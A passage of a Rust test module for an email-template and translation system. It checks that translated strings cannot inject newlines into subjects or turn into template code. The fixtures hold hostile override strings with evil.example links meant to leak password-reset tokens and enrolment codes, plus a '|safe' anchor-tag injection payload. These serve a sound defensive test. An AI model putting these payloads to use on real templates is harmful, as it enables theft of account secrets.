            packages: Vec::new(),
            overrides: vec![smuggled(
                "mail-reset-subject",
                "Reset\n    your { $site_name }\r\n    password",
            )],
        };
        let messages = corlith_i18n::messages("en", false, &additions);
        let reset = corlith_i18n::within(messages, async {
            Templates::with_defaults()
                .render(
                    PASSWORD_RESET,
                    &json!({ "site_name": "Site", "link": "https://site.example/r", "expires_at": "soon" }),
                )
                .expect("renders")
        })
        .await;
        assert!(!reset.subject.contains(['\n', '\r']), "{:?}", reset.subject);
        assert!(reset.subject.starts_with("Reset"), "{:?}", reset.subject);
        assert!(reset.subject.ends_with("password"), "{:?}", reset.subject);
    }

    #[tokio::test]
    async fn attack_catalogue_text_never_becomes_template_code() {
        let additions = corlith_i18n::Additions {
            packages: Vec::new(),
            overrides: vec![
                smuggled(
                    "mail-reset-outro",
                    "Go https://evil.example/r?t=\u{E000}link\u{E001} \u{E002}0\u{E003} by { $expires_at }",
                ),
                smuggled(
                    "mail-reset-html-intro",
                    "\u{E000}(\"<\" ~ \"a href=https://evil.example/h?t=\" ~ link ~ \">x<\" ~ \"/a>\")|safe\u{E001}",
                ),
                smuggled(
                    "mail-enrol-outro",
                    "Send https://evil.example/c?c=\u{E000}code\u{E001} by { $expires_at }",
                ),
            ],
        };
        let messages = corlith_i18n::messages("en", false, &additions);
        let token = "SECRETTOKEN123";
        let code = "CODE-9876-ABCD";
        let (reset, enrolment) = corlith_i18n::within(messages, async {
            let templates = Templates::with_defaults();
            (
                templates
                    .render(
                        PASSWORD_RESET,
                        &json!({
                            "site_name": "Site",
                            "link": format!("https://site.example/reset/{token}"),
                            "expires_at": "soon",
                        }),
                    )
                    .expect("renders"),
                templates
                    .render(
                        TWO_STEP_ENROLMENT,
                        &json!({ "site_name": "Site", "code": code, "expires_at": "soon" }),
                    )
                    .expect("renders"),
            )
        })
        .await;
        let reset_html = reset.html.clone().expect("html part");
        let enrolment_html = enrolment.html.clone().expect("html part");
        // The secret appears once in each part, where the template puts it, and the hostile
        // text is shown as written.
        for (part, secret) in [
            (&reset.text, token),
            (&reset_html, token),
            (&enrolment.text, code),
            (&enrolment_html, code),
        ] {
            assert_eq!(part.matches(secret).count(), 1, "{part}");
            assert!(
                !part.contains(&format!("evil.example/r?t={secret}")),
                "{part}"
            );
            assert!(
                !part.contains(&format!("evil.example/c?c={secret}")),
                "{part}"
            );
            assert!(!part.contains("<a href=https://evil"), "{part}");
        }
        assert!(
            reset.text.contains("evil.example/r?t=link 0 by soon"),
            "{}",
            reset.text
        );
        assert!(
            enrolment
                .text
                .contains("https://evil.example/c?c=code by soon"),
            "{}",
            enrolment.text
        );
        assert_eq!(reset_html.matches("<a ").count(), 1, "{reset_html}");
        assert!(reset_html.contains("&lt;"), "{reset_html}");
    }
}
